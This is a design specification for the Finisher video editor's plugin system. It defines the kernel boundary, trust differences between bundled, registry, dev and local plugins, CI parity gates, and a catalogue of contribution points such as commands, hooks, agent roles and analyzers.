# Plugins as first-class citizens, with deep customisation — Design

- **Status:** revision 14 (2026-11-18; §14's questions decided, §14.0). Design only, with three exceptions: the two hook security fixes that this document's third review found (§4.6 part 1, §6.3 M1a) are built and on the integration branch at `dc79f6cb`; the owner's fail-closed decision for plugin hooks (§4.6 part 2, S4) is built (`f9d96ae2`, review `fd8c6da9`); and Batch W part 2 built the D5 versioning contract (§3.14), the `ui` key shape (§3.13) and the slot schema checker's home (§3.7). Nothing else here is built. It was asked for by the owner on 2026-11-15. Each revision answers an independent review of the one before; §15 records every round.
- **Parent:** `docs/specs/2026-11-01-finisher-architecture-design.md` (cited as *arch §n*): D8, D24, §4 rule 6, §8.3, §10, §14, §15, §17.
- **Builds on:** the plugins spec `docs/specs/2026-11-07-sub-project-8-plugins-design.md`, revision 4 (*pl §n*; 8A and 8B as built in pl §23 and §24); the agent spec `docs/specs/2026-11-07-sub-project-7-agent-runtime-design.md` (*agent §n*; roles, saved prompts, rules and approvals as built in 7B, the sandbox in 7C, hooks in 7F); the media spec `docs/specs/2026-11-07-sub-project-6-media-engine-design.md` (*media §n*); the control-plane spec `docs/specs/2026-11-07-sub-project-5-control-plane-design.md` (*cp §n*).
- **Precedence:** where this document and an "As built" paragraph of pl, agent, media or cp differ, the as-built paragraph wins and §12 lists the difference. This document adds a principle, a catalogue, a customisation model and the contract for UI surfaces; it changes as-built behaviour of 8A, 8B, 7B and 7F only where §11 lists the amendment, and each of those is the owner's to accept (§14 question 15).
- **House style:** as the sub-project 4 spec. Batches named here (8I–8L) each get their own plan; sections are rewritten "as built" when a batch lands.
- **Amended 2026-11-19 (owner): architecture audit decisions.** Arch D38, D39, D45, D46, D47, D48, D50, D52, D53 and D54 are marked where they change the text, in §2.1, §2.2, §2.5, §2.6, §3.1–§3.3, §3.14, §4.1, §4.2, §5.4, §6.1, §7.1, §7.5, §8.2, §10, §11 and §14.0; none of them is built yet.

---

## 1. Goal, scope and non-goals

### 1.1 Goal

Arch D8 calls plugins first-class and arch §14.1 says first-party plugins "use the same API, manifest and registry protocol as third-party ones". Sub-project 8 built the trust half of that (packages, TUF, plans, the host, reach checks). This document fixes the other half:

1. **A precise meaning of "first-class"** and gates that keep it true (§2).
2. **One catalogue of every contribution point** (§3): who owns its schema, how the host uses it, what it needs, how it is versioned, and whether it is built.
3. **A customisation model** (§4): how bundled, plugin, workspace, user and project definitions layer, compose and are pinned, so that a person can tailor Finisher heavily and a project still renders the same everywhere.
4. **The UI extension contract** (§5) that pl §1.2 left to sub-project 9, including how surfaces work before a desktop shell exists.
5. **The safety analysis** for all of it (§6), the developer experience (§7) and where each part is built (§8).

### 1.2 Non-goals

- **No new trust model.** Packages, TUF, install plans, human-only installs, `invoker ∩ grants`, reach checks, authority keys, brokered egress and the `plugin` sandbox profile stay exactly as pl §3–§6, §12 and §16.1 and agent §8.10 record them.
- **No primitive ops from plugins** (D24; pl principle 5). §2.2 explains why this is the one capability exception and what plugins get instead.
- **Not the frontend.** Sub-project 9 designs the editor, the components and the shell. §5 fixes only what a plugin may declare, what the host must enforce, and what sub-project 9 must render; §5.11 lists what it still has to design.
- **No in-process plugin code**, in the server, the workers or the client (pl §1.3 cut the WebAssembly runtime; §5.1 keeps plugin code out of the client's own context).
- **No plugin-to-plugin dependencies** (arch §15 rule 5). Composition is through the host (§4.5).

### 1.3 Success

- A third party can build, with the public SDKs and no private door, anything a bundled plugin does (§2.4's fork test passes in CI for every bundled plugin).
- A person can change defaults, names, looks, agent behaviour, keys and layout without editing a package, and a project they send to another machine means the same there: the same ops, parameters and inputs, rendering equal within the media tolerance tiers (media §13.2, §13.4) whatever is installed or customised on that machine (§4.1; the one exception is an effect input in §3.3's `artifact` mode, if the owner accepts it).
- No customisation path widens a permission or installs code, and no plugin *output* (a result, an error, hook context, a command's or definition's metadata) reaches a model unlabelled. Two things are deliberately outside that: agent-facing content (a role's prompt, a skill) whose exact text a person approved, and content a plugin wrote into the project or an artifact, which is project content attributed on record, not inline (§6.3).

---

## 2. The principle and its test

### 2.1 Definition

**First-class** means three things, each checkable:

- **Parity of capability.** Whatever the host does for a bundled plugin it does for a third-party plugin that declares the same contribution and holds the same grants. No host code path gives capability by publisher, id or `source`.
- **One contract.** Bundled and third-party plugins share one manifest (`finisher-plugin.json`, pl §4.1), one permission vocabulary (pl §4.1, §4.3), one host API (pl §3.6) with one version number, one protocol (the `fin-jobs` envelope, pl §3.4), one validator (`fin-plugin-api::validate`) and one conformance harness (`fin-plugin-test`, pl §7.4).
  - *Superseded in part (owner decision 2026-11-19, arch D39, D46):* the plugin protocol has **its own version**, separate from the internal `fin-jobs` worker envelope, and the host API is versioned by named features plus a major, not by one linear number (§3.14). Both are built: feature ids with #300 (2026-11-21), plugin protocol 1.0 with #312 (2026-11-22; plugins §3.4).
- **Dogfooding.** Every Finisher *feature* that is not kernel (§2.2) ships as a bundled plugin, so the public contract is exercised by the product itself and cannot fall behind it.

**Decision P1.** The unit of parity is the **contribution point**, not the feature: for each point of §3 the question "can a third party do this?" has one answer, written in the catalogue.

### 2.2 The kernel, and the one exception

Arch §14.1's small kernel is: op log, edit engine, compositor, audio, jobs, plugin host, gateway. Stated as a rule:

> **The kernel is what must behave identically on every machine and in every client, or what decides trust.** Everything else is a feature, and features are plugins.

| Kernel area | Why it is kernel | What plugins get instead |
|---|---|---|
| **Primitive ops and the model** (`fin-core`, AGENTS.md "primitive ops live only in `fin-core`") | an op log replays the same on every machine and in `fin-wasm`; an op the reader lacks makes a project unreadable (core §2.6) | transactions of primitive ops (pl §3.8), `compose` builders over artifacts (pl §8.8), typed extension slots (§3.7) |
| **Eval, the render graph, the real-time mixer** | deterministic and in-process: eval and the mixer are bit-identical native and WASM, the render graph equal within the tolerance tiers (media §8.4, §13.2, §13.4) | data the kernel evaluates: WGSL effects, transitions and LUTs behind an ABI (pl §10.4), ParamSpecs, presets; offline processors as jobs (pl §10.2) |
| **Store, branches, sync, jobs** | durability and concurrency | job kinds of their own (pl §3.6 `job.submit`) |
| **Auth, scopes, rules, approvals, the sandbox, the plugin host, human-only operations** | they decide trust; a plugin that could replace them could grant itself anything | hooks that can block (agent §9), rules that match plugin commands (agent §7.2) |
| **The shell's own UI** (§5.2): timeline, preview, transport, branch bar, conversation, review mode, settings, the plugin manager and every trust dialog | the client counterpart of the above: it must stay fast, and trust dialogs must be unforgeable | declarative surfaces and sandboxed panels (§5) |

**Decided (owner, 2026-11-19; arch D47):** primitive ops stay kernel (D24 stands), but four vocabularies of the model open to plugin packs: **analysis artifact kinds** (publisher-qualified names, not a closed enum), **transitions** (a kind name plus parameters, with a two-input shader ABI), **masks** (an item carries a list of masks: matte asset, shape, track matte) and **generator items** (an item kind whose pixels come from a pack shader). As built the other three are closed (`fin-core`'s `ArtifactKind` was a fixed enum until #313): `TransitionKind` is `crossfade | dissolve` and a transition has no params, an item holds one optional `mask`, and no generator item kind exists. Masks and generators are persisted-format changes and ride U2 stage 1's model bump (sp4 §4.9.5) where they can, otherwise their own additive step (arch D39). Owner, 2026-11-23: open transition kinds and params and the generator item kind ride the breaking schema 8 → 9 step instead (vocabularies plan Tasks 3, 5); masks and caption pins take their own additive steps. Artifact kinds: **built with #313 (2026-11-22)**, publisher-qualified (`@pub/name:<kind>`, built-ins bare; pl §8.1). Design: the transition ABI and `Transition.params` (8H plan), the mask list and the generator item kind (U2 stage 1 plan, or their own).

**Primitive ops are the visible face of that rule**, and the only *capability* a bundled feature has that no plugin can ever have. Nothing else may be withheld by design; what is withheld today is a debt (§2.6).

### 2.3 Differences that are allowed: trust, never capability

A plugin's **source** (`bundled | registry | dev` as built, pl §5.1; `local` is new here) may change how much the host trusts it, and nothing else. The complete list, all as built unless marked:

| Difference | Bundled | Registry | Dev | Local (**new**, 8I) | Source |
|---|---|---|---|---|---|
| What it is | shipped in the app's resources | installed from a registry | one unpacked folder for one server run | a person's own content packs `@local/user` and `@local/workspace` in server data (§4.2); **content only** | pl §5.1, §5.2, §5.5; §4.2 here |
| Verified by | compiled-in tree hashes (and the app signature from sub-project 11) | TUF metadata under a pinned root | nothing; console approval per run | nothing: they are the person's files, protected as the rest of server data is (§4.2) | pl §5.2, §5.5 |
| Installed and updated by | the app, without a plan (`system:bundled`, audited `auto: true`) | a person's plan; code never auto-updates | the console, for one server run | the person editing the folder; no plan | pl §5.2, §5.3 |
| `thirdPartyCode` warning | no | yes, on every install and update of code | console warning | — (no code) | pl §3.1, §5.3 |
| Removable | no (can be disabled) | yes | gone at server stop | the person deletes the files | pl §5.3 |
| Publisher scopes | the reserved `@finisher`, `@fin`, `@official`, `@system` | any other | `@dev` | exactly `@local/user` and `@local/workspace` (`@local` is reserved, pl §4.1; no bundled plugin may use it) | pl §4.1 |
| Named in diagnostics | by name, from closed tables | keyed hash | keyed hash | the two fixed names | pl §11 |
| Licence class `unknown` | refused | a warning in the plan | a warning | `unknown` is not flagged (these packs are never published through a registry); `nonCommercial` is refused, as for every source | pl §4.3 (as built) |
| Visible to `agent` and `mcp` principals | yes | yes | never | yes | pl §3.8, §5.5 |
| Default agent rule for plugins that can send data out (**new**, M5, §6.3) | exempt: its origins and catalogs ship and are reviewed with the app | `ask` | never offered to agents | — (no code) | §14 question 10 |
| A short name without an alias (**new**, §4.4) | yes | no: qualified id, or a person's alias | no | yes: the person named it | §4.4 |
| Fallback when a capability has several providers and no default is set (**new**, §4.5) | the bundled provider | none: `PROVIDER_AMBIGUOUS` | none | — | §4.5 |
| Key chords (**new**, §4.5) | the default keymap; a plugin's proposal cannot displace it | fills free chords only | fills free chords only | binds any free or taken chord; reserved chords only from `@local/user`, never from `@local/workspace` (§5.5); trust-dialog actions never | §4.5, §5.5 |

The last three rows are conveniences of provenance, not capability: each is what "shipped and reviewed with the app" or "the person's own" buys, and a person's alias, default or binding gives any plugin the same. **The fork test (§2.4) therefore addresses a fork by qualified ids, sets its defaults explicitly, and binds its keys in the `user` layer.**

`ValidateCtx` gains the source class `local`, which admits exactly `@local/user` and `@local/workspace` (8A's `validate` refuses reserved publishers outside bundled sources, pl §4.1; an amendment, §11).

**Decision P2.** This table is closed. A new source-dependent branch in host code is a design change that amends this table first. Permissions, reach, limits, rate limits, sandbox profile, host API methods, contribution kinds and UI surfaces are the same for every source.

### 2.4 The tests (CI gates)

1. **The fork test.** For each bundled plugin: copy its tree, rewrite its id to a test publisher, pack it with `fin-plugin pack`, publish it to a throwaway local registry, install it through a plan, and run its conformance profile and its e2e scenario. It must behave as the bundled original apart from the rows of §2.3. A bundled plugin that needs anything a fork cannot have fails the gate.
2. **The deletion test.** With every bundled plugin disabled, the server starts, a project opens, primitive-op edits commit, and `fin view` and `fin look` work. Each feature returns when its plugin is enabled, with no restart.
3. **No private door.** A static gate (`pnpm gates`) refuses any read of `source`, a publisher scope or a plugin id in host code outside an allow-listed file set (the sites of §2.3). The allow-list is reviewed like a licence exception.
4. **One table.** `fin_plugin_api::features::HOST_FEATURES` (read through `consumable(features)`; arch D39, #300, §3.14) stays the only place that says which contribution kinds a host consumes and which methods it serves (pl §4.2); the handbook's rows for consumable kinds are generated from it plus doc comments, and a drift gate compares them. Designed and new kinds are listed by hand in §3 until their batch makes them consumable.

Gates 3 and 4 need nothing that is not built. Gate 1 can run today for `@finisher/captions-basic` and the two SDK examples. Gate 2 becomes meaningful with the first bundled code plugin (8C).

### 2.5 Dogfooding: which built-ins take plugin form

| Feature | Today | Plugin form | When |
|---|---|---|---|
| Caption presets `bold`, `clean`, `punch` | `@finisher/captions-basic` (built, 8A); also `fin-core`'s built-in `preset:<name>` styles and safe zones, read by name (below) | — | pack done; the `fin-core` presets are not (arch D48) |
| Speech, scenes, audio analysis, search, reframe | designed as `@finisher/speech|scenes|audio|search|reframe` over one binary `fin-analyze` (pl §8) | — | 8C–8F |
| Generation | designed as `@finisher/openrouter`, `@finisher/fal` (pl §9.4) | — | 8G |
| Chroma and luma keying | designed as `@finisher/key-matte` (pl §10.3) | — | 8H |
| **Agent roles** (`editor`, `critic`, `fixer`, `clip-finder`, `caption-stylist`, `colourist`, `mixer`) | files in `apps/finisherd/src/agent/roles/*.json`, read at start (agent §6.2, built 7B) | **`@finisher/agents`**, contributing `roles` | 8J (§8) |
| **Saved prompt `make-shorts`** | `agent/prompts/*.json` (agent §6.4, built 7B) | `@finisher/agents`, contributing `prompts` | 8J |
| **`fin guide` skills** | not built (7G) | `@finisher/agents`, contributing `skills` | with 7G |
| **Format templates** (`social-9x16-1080p`, `master-16x9-1080p`, `master-16x9-2160p`, `av1-web`) | planned as JSON files compiled into `fin-media` (`export/templates/*.json`, read by `template::first_party()`; 6E plan Decision 2) | **`@finisher/formats`**, contributing `formatTemplates` | 6E or sub-project 11 (§14 question 2) |
| QA profiles, critic rubrics | not built (sub-project 10) | `@finisher/review`, contributing `qaProfiles`, `rubrics` | sub-project 10 |
| Lottie and caption template packs, edit presets, ducking rules | not built | content packs (already the plan, pl §4.2) | sub-project 11, 8D |
| Default theme, keymap and layout | not built | **`@finisher/ui-defaults`**, contributing `ui.themes`, `ui.keymaps`, `ui.layouts` | sub-project 9 |
| Left-rail feature entries (Captions, Effects, Audio, Generate, Templates; arch §17) | not built | `ui.railItems` of the bundled plugins that own each feature | sub-project 9 |

*Corrected (owner decision 2026-11-19, arch D48):* the caption-presets row was marked done, but the presets also live in `fin-core`: the built-in styles `preset:bold`, `preset:clean`, `preset:punch` and `preset:subtitle` and the named safe zones (`fin-core::captions::presets`). A caption's `style` names a preset and a style's `safeZone` names a zone, and eval reads `fin-core`'s current tables by those names (`captions::style_of`, `eval/caption_paint.rs`), so a later release would move existing captions. Arch D48: **caption presets and safe zones are copied into the record when applied**; a name may be kept as provenance only. Until the plan that builds arch D48 lands, records name them as described here. Design: the model step that copies them and how records that name a preset or a zone are upgraded, in that plan.

*Design (2026-11-23, #316; plan `2026-11-23-arch-vocabularies.md` Task 1):* the names now read **frozen v1 tables** (`fin-core::captions::frozen_v1`, never edited) on render and on replay (a `style.add` from a preset and a reset to a default replayed against the running release's tables too), so no release moves a committed caption; `captions::presets` is the catalogue builders offer. Copying built-ins into the record on apply is the same plan's Task 4; the row stays open until then.

*As built (2026-11-24, #316; plan Task 4; model schema 10):* row done. Builders copy a built-in preset into a project style (`CaptionStyle.origin` its name, provenance only) and a safe zone into `CaptionStyle.safeArea`; a stored name keeps its frozen v1 meaning. Host features `model:captionstyle.safeArea`, `model:captionstyle.origin`, `model:style.setSafeArea`; the SDK's recorded set gains `SafeArea` and `StyleSetSafeArea`.

**Each new bundled pack needs a row in `fin-core`'s closed `BUNDLED_PLUGINS` name table** (`crates/fin-core/src/events/plugin_names.rs`, pl §11; today it holds `finisher/captions-basic` only), in the batch that adds the pack.

**No kernel fallback hides a disabled pack.** With `@finisher/formats` disabled, `fin render` without a template it can resolve fails with `NAME_UNQUALIFIED` and the pack to enable in its `fix`; the kernel keeps no template of its own once that pack exists (until then, under question 2's fallback, 6E's compiled-in templates remain). The same holds for roles: with `@finisher/agents` disabled, `editor` does not resolve.

**What stays kernel on purpose:** the built-in effect kinds `colorAdjust`, `lut`, `blur` and the 6C audio effect kinds (they are `fin-core`'s `&'static` ParamSpecs, valid in every project without a pin, pl §10.4), the base font catalog (packs may add, never shadow, pl §4.2), the native `.otio` adapter (D12), and the three agent providers (§2.6).

### 2.6 Parity gaps (debts, not exceptions)

Each row is something a bundled feature can do and no third-party plugin can. None is a design exception; each has an owner.

| # | Gap | Why it exists | Close by |
|---|---|---|---|
| G1 | **Real-time audio effects.** `eq`, `compressor`, `gate`, `deEsser` run in the mixer; third parties get only offline `audioProcessors` | pl Decision 2: no in-process runtime in v1 | after v1, with the WebAssembly runtime; until then **named chains of kernel audio effects** are contributable as `editPresets` (§3.5) |
| G2 | **Agent providers.** Codex, Claude Code and the built-in loop are in the runtime; `agentProviders` is reserved | the adapter contract (agent §4.1) is in-process TypeScript that handles sign-in homes and the sandbox | after v1 (pl §1.2); needs an out-of-process adapter protocol |
| G3 | **Effects that read analysis data.** A pack effect is one fragment function over one source and a uniform block (media §5.1, pl §10.4). The beautifier (`archive/beautifier/PORT.md` §1) needs per-frame masks and landmark data as textures, and several passes | the v1 ABI refuses textures and bindings beyond the source | **effect ABI 2** (§3.3): auxiliary textures and multi-pass, with the auxiliary data either a project asset or regenerated per machine; planned with 8H, built after it (§14 question 9) |
| G4 | **Importers, exporters and publish targets** | pl §1.3 cut `importers`; no warm kind has file inputs (pl §3.5) | a cold file-bearing command kind (§3.11), after 8C |
| G5 | **Extension slots** | pl §1.3 cut `slots` | with 8H, as a model change with its own version (§3.7, §14 question 5) |
| G6 | **UI** | pl §1.2 | §5, sub-project 9 |
| G7 | **Cloud embedders** | pl §1.3, D29 | after v1 |

- **G2 and arch D52 (2026-11-19):** Claude Code and Codex are local-only providers; in the cloud the provider is the built-in loop behind a `ModelGateway` interface, so the hosted cloud does not depend on G2. §14.0 answer 1 (G2 gets a named batch) stands.
- **G3.** *Superseded (owner decision 2026-11-19, arch D48):* "effect ABI 2" is not a separate ABI. The one public effect ABI is the stage ABI the built-in effects use (§3.3), which already has multi-pass and input textures beyond the source; where an input's data comes from stays §14.0 answer 9's derived asset. G3 closes when 8H publishes that ABI.
  - **Design (2026-11-19, #315; for 8H to confirm):** the public stage ABI's form is plugins §10.4's design note: shader passes only, a frozen prelude, a 64-byte header (sizes, axis scale, item time, frame, a stable seed, reserved bytes), a declared pad, at most 8 passes that never upscale, up to 4 static PNG textures and up to 4 asset inputs bound by asset id (answer 9's binding, so the beautifier's derived data has one); G3 still closes with 8H. The oracle for pack effects is an open owner question there.
  - **Design (2026-11-23, #315; for 8H to confirm):** the seed is BLAKE3 over the **effect id** (a split keeps effect ids, so both halves get one seed), not over item and effect ids; an asset input is stored as an asset-typed parameter in `Effect.params` (no `Effect.inputs`; the four-input bound and its rules stay); offsets 36 (`progress`) and 40 (`duration`) are reserved by name, provisional; the header constants, `encode_header` and `seed` are fixed in `fin-plugin-api::stage_abi`. *Decided (owner, 2026-11-23):* the oracle for pack effects, transitions and generators is a software-adapter GPU render (lavapipe or WARP) at the T1/T5 numbers (media §13.2).
- **G5** is unchanged by arch D47: slots stay their own model change with 8H (§3.7), classed additive or breaking under arch D39 by their plan.
- **Open vocabularies (arch D47, 2026-11-19).** Analysis artifact kinds, transitions, masks and generator items were closed to packs while a bundled feature could add a member with a release: a parity gap outside G1–G7. Arch D47 opens them (§2.2, §3.3); artifact kinds built with #313 (2026-11-22), the other three designed, not built.

---

## 3. The contribution-point catalogue

### 3.1 How to read it

- **Key** is the name under `contributes` in the manifest. **Kind** is `content` (data only, a content pack may carry it) or `code` (needs a code plugin).
- **Schema owner** is the crate or package whose types are the contract; TypeScript types are always generated from it (AGENTS.md).
- **Status** is one of: **built** (with the host API minor that made it consumable), **designed** (in pl, agent or media, with its batch), **decided** (an owner decision not yet built), **new** (proposed here, with its batch from §8), **cut** (from v1, by pl §1.3).
- **Risk** is pl §4.3's class. Every code contribution also carries the risk of its permissions and, from a registry, the `thirdPartyCode` warning.
- Unless a row says otherwise: a contribution is validated at install by `fin-plugin-api::validate` with the consumer's check injected (`ContentChecks`, pl §4.1), is served only while its plugin is installed, enabled, not revoked and enabled for the project (§4.6), and is identified by a **qualified id** `@publisher/name:<local name>` (§4.4).
- **Feature id.** *Decided (owner, 2026-11-19; arch D39):* every row of this catalogue gets a host-API **feature id**; a manifest declares the features it requires and the host announces the ones it has (§3.14).
  - **Design (2026-11-21, #300; built):** the **Feature** column below is the id of each **built** row, and of each host method and field a plugin may rely on; every designed, decided, new or cut row is `—` until the batch that makes it consumable assigns its id, in the same commit as `fin-plugin-api` `features::HOST_FEATURES` (the one table; a test fails a consumed kind or a typed method without exactly one id). The grammar and the rules are in §3.14 and pl §3.4.

| Row | Feature | Since (legacy minor) |
|---|---|---|
| `fontCatalogs` (§3.6) | `kind:fontCatalogs` | 1.0 |
| `captionStyles` (§3.6) | `kind:captionStyles` | 1.0 |
| `commands` (§3.2) | `kind:commands` | 1.1 |
| `hooks` (§3.2) | `kind:hooks` | 1.2 |
| `hooks[].onTimeout` | `field:hooks[].onTimeout` | 1.3 |
| `formatTemplates` (§3.6) | `kind:formatTemplates` | 1.3 |
| `analyzers` (§3.3; consumable since 8C Task 15a) | `kind:analyzers` | 1.4 |
| model schema 8, `asset.update` (7G Task 9) | `model:asset.update` | 1.5 |
| `formatTemplates[].video.encoder` (6E Task 32) | `field:formatTemplates[].video.encoder` | 1.6 |
| `analyzers[].artifact` naming a pack kind `@pub/name:<kind>` (#313) | `field:analyzers[].artifact.qualified` | — (after the freeze: required in `requires`) |
| `analyzers[].artifactSchema`, a pack kind's format (#451) | `field:analyzers[].artifactSchema` | — (after the freeze: required in `requires`) |
| `commands[].aliases`, a command's old names (#550, pl §3.8 item 6) | `field:commands[].aliases` | — (after the freeze: required in `requires`) |
| host methods `project.snapshot`, `project.view`, `net.fetch`, `net.read`, `log` (pl §3.6) | `call:<method>` | 1.1 |
| host methods `media.pcm`, `analysis.get`, `analysis.find`, `job.submit` (typed; `features::PENDING_FEATURES` until 8C Task 16 serves them: neither announced nor accepted in `requires`) | `call:<method>` once served | 1.4 |
| reserved `media.frames`, `media.file`, `secret.grant` | `—` (`call:<method>` when served) | — |
| every other row of §3.2–§3.13 | `—` | — |

### 3.2 Agent

| Key | Kind | Schema owner | How the host uses it | Permissions, risk | Status |
|---|---|---|---|---|---|
| `commands` | code | `fin-plugin-api` (`args` is the schema subset, pl §4.2) | `command.run` as a `plugin.command` job; named `plugin:<id>/<cmd>`; `fin @<id> <cmd>`; MCP under the same name; the returned transaction commits under the invoker with `Tx.via` (pl §3.8) | `project:read`, `project:write`, `net`; per permissions | **built**, host API 1.1 (8B) |
| `hooks` | code | `fin-plugin-api::protocol::hook` | `plugin.hook` job per event, replies `allow \| block \| context`; no `modify` (agent §9.1–9.2) | `hooks:observe` (medium; high with `net`) | **built**, host API 1.2 (7F) |
| `roles` | content | role schema v1 (agent §6.2), moved to Rust (below) | `agent.session.start {role: "@pub/pack:role"}`; a pack role may narrow its mode, never widen it; its rules are the `role` layer | agent-facing: medium, never auto-updated (pl §5.3). A role is **more than text**: its `tools.allow`, `models`, `budget` and `spawn` are shown line by line in the install plan | **designed**; consumer is new (8J) |
| `prompts` | content | saved-prompt schema (agent §6.4), moved to Rust (below) | `agent.savedPrompt.list|run`; people only | agent-facing: medium | **designed**; consumer is new (8J) |
| `skills` | content | set by 7G (`fin guide` topics, progressive disclosure, arch §9.1) | `fin guide <topic>`; a role's `prompt.skills` | agent-facing: medium | **designed**; with 7G |
| `rubrics` | content | sub-project 10 | the critic's rubric set (arch §11) | agent-facing: medium | **designed**; sub-project 10 |
| `agentProviders` | code | agent §4.1's adapter contract, as a protocol | — | high | **reserved**, after v1 (gap G2) |

- **"External tools"** (arch §14.2) has no key of its own: an agent's tool protocol is `fin` (agent §4.3), so a plugin's tools *are* its `commands`, which reach MCP clients through the adapter.
- **Command names and the registry.** *Decided (owner, 2026-11-19; arch D54), 7G builds it; not built:* the command registry is the single source; each command has a stable id and optional aliases with a deprecation window, and a gate fails on a rename without an alias. Design, in the 7G plan: whether the `fin` command names that pack content holds (a role's `tools.allow`, a prompt, a skill, a rule, a keybinding or menu entry, a workflow step, §3.8–§3.9) resolve through those ids and aliases, and how registry names such as `plugin:@pub/name/cmd` map to the MCP and model tool-name grammars. *Design (2026-11-23, #325), as built (tool names):* a built-in command's tool name is its id with `.` → `_`; a plugin command `plugin:@pub/name/cmd` is `x_pub_name_cmd` up to 48 characters, else `x_<its first 26 characters, less a trailing _>_<16 hex digits of BLAKE3 over the full name>` (45 or 44 characters, never holding `__`); a table, never parsing, maps a tool name back and refuses a collision (`TOOL_NAME_COLLISION`). Grammars, sources and the gate: agent spec §4.3.
  - **Design (2026-11-23, #325), as built for `fin`'s own commands:** rules, remembered approvals, role rules and hook matches resolve a renamed command's old names through the registry's aliases (agent spec §11.2); a pack's rule, role and skill content will resolve through the same functions when those kinds are consumed (7G OD9). A role's `tools.allow` holds tool names, not command names. **Plugin commands** (`plugin:@pub/name/cmd`): their manifests list old names (#550) under the window and the re-pointing rule the publish gate and the host enforce (#727, pl §3.8 item 6).
- **A plugin command's write follows the same-branch rule.** *Decided (owner, 2026-11-19; arch D41):* its transaction carries the invoking agent's `seenRev`, and the host checks the transaction's conflict footprint over `(seenRev, head]`. As built, the host pins the snapshot when the command starts and sends that rev as the base. Design: how `seenRev` reaches `plugin.command.run`, in the arch D41 plan (Task 5): the host reads the invoker's cursor; no payload field for agents. *Design (2026-11-23, #303; arch D41 plan `2026-11-23-arch-seen-rev.md` Task 5; built, server side):* the host reads an `agent` or `mcp` invoker's read cursor (sub-project 7 §5.5) **once, when the command is invoked**, beside the snapshot pin, and passes it with the nested commit in the trusted host options (`HostCommit.seen`, under the host's symbol: no client can set it); the chain stamps the commit's `seenRev` from it and never reads the table again, so a read the agent makes while the plugin runs does not widen what the command was invoked under. With no cursor the write is blind (the pin's rev) and seeds the cursor once committed. Such an invoker's `PluginCommandRunRequest.seenRev` is ignored; any other invoker's (a person's `fin`, Task 8) goes into the transaction as sent. The plugin learns and sets nothing new (`CommandRun.rev` stays the pinned rev). A seen-rev refusal is the existing `outcome: "conflict"`. *Switched on (#634):* the store judges the stamped tx (sub-project 4 §4.3); the conflict carries the `CONFLICT`'s details in `PluginCommandRunResult.details` (`seen`, `conflicts` each naming its `since` record), so `fin plugin run` can name the other author; a dry run is planned by the store and judged as the commit would be (before, the host's dry run never reached the store); a person's payload `seenRev` is judged at the payload's `seenGeneration`, the generation it was read at (#690); without one, at the pinned snapshot's. Only a `CONFLICT` is the outcome `conflict` (the judgment's refusals, a window past the cap's `SEEN_TOO_OLD` included); a cursor from a rewound line (`HISTORY_REWOUND {seenRev}`) leaves as the RPC's error, as a rewind of the pinned base always did (`command-run.ts` maps `CONFLICT` only; decided #634 review): it says "the history this was read on is gone", not "this edit met another", and keeps its own exit code.
- **Agent-facing content from a pack is data to the runtime and text to a model.** §6.3 states the rules that text follows.
- **A role's authority comes from what it declares and what a person recorded, never from its name.** Built code authorises by the role *string*: the `auto` merge gate asks whether a verdict's session is the critic (`by.role !== CRITIC_ROLE`, `agent/auto-merge.ts`; `CRITIC_ROLE = "critic"`, `agent/outcomes.ts`), admits sessions by `autoMerge.roles`, labels verdicts `by: critic`, places a critic's root under the branch it reviews (`agent/runtime.ts`), applies the critic's branch rule (`agent/credentials.ts`), and checks `autoMerge.roles` against the loaded role names (`reviews/policy.ts`). Once roles are pack content with aliases and `@local` definitions, a session started as `critic` could be a person's own role, an aliased one or an installed pack's. Comparing with the bundled role's id instead would make a capability depend on a plugin's id, which P2 forbids (§2.3) and gate 3 refuses (§2.4). So from 8J:
  - a session stores its role's **qualified id** and content hash (§4.1);
  - **being a critic is a property a role declares** (`critic: true` in the role schema). It brings the critic's branch rule and the `by: critic` attribution. Any pack's role, or a person's own, may declare it, and the install plan says so in words, with the role's tools, models, budget and spawn list;
  - **which critics satisfy the `auto` merge gate is the person's record**: enabling the policy records `critics: [{id, sha256}]` and `roles` as qualified ids. The console proposes the role the short name `critic` resolves to at that moment by §4.4 (the bundled one unless the person aliased or defined their own; that is the "short name without an alias" row of §2.3, not a new source branch), shows it, and records what the person confirms. **The gate needs both** a recorded entry and a role that declares `critic: true`; recording a role without it is refused, since such a role lacks the branch rule and the reviewed-head hash the gate reads. The gate compares a verdict's session with that record (§4.7). No literal role or plugin id is in host code, so a fork of `@finisher/agents` passes the fork test once a person records its critic;
  - branch names and the session author keep the local name (which is what `openSession`'s lower-case-name check still receives); in diagnostics a non-bundled role is `other` (`AGENT_ROLES`, agent §6.2), whatever it is called, and a verdict's `by: critic` attribution carries the role's qualified id, so a dataset can tell a bundled critic's verdict from another's.

  An amendment to 7B (§11).
- **Where the schemas live.** Role and saved-prompt schemas are Effect Schema in `@finisher/contracts` today, but install validation and the offline `fin-plugin validate` are Rust (pl §4.1). So the role and saved-prompt schemas move into `fin-plugin-api` as Rust types with JSON Schema export (8J), and `profiles`, `settings` and the kernel key table are **born there** (8I); the TypeScript is generated from them (AGENTS.md) and `@finisher/contracts` keeps the RPC envelopes. 8I and 8J can both start now, so whichever lands first creates the module.
- **The server's default rules stop living in role files.** As built, every bundled role carries `default.plugin-install`, `default.render-long-draft`, `default.asset-add` and `default.workspace-gc` (agent §6.2; since #731, 2026-11-25, `default.workspace-gc` is gone, replaced by a built-in managed ask on every non-person's gc deletion, agent §11.1); a pack role or a person's own role would silently lack them. 8J makes them a **server layer every role inherits**, which no role file can drop: a new rule layer, `default`, that binds every `agent` principal (§6.3 M5; an amendment to 7B, §11).
- **References between packs are by qualified id and are checked at use, not at install** (a prompt naming `@finisher/agents:clip-finder`, a profile naming another pack's style). A missing target makes that one entry unavailable with a `problem`; nothing is installed or ordered because of it, so arch §15 rule 5 (no plugin-to-plugin dependencies) holds.

### 3.3 Media

| Key | Kind | Schema owner | How the host uses it | Permissions, risk | Status |
|---|---|---|---|---|---|
| `analyzers` | code | `fin-core::analysis` (artifact types), `fin-plugin-api` | `analyze.run` in a job; host calls `media.pcm`, `media.frames`, `analysis.get|find`, `job.*`; results are artifacts, then annotations or ops through `compose` builders (pl §8) | `media:read`, `gpu`, `jobs:submit`; `models` in the manifest | **designed**, 8C; artifact kinds publisher-qualified (`@pub/name:<kind>`), built with #313 (types, validation, cache) |
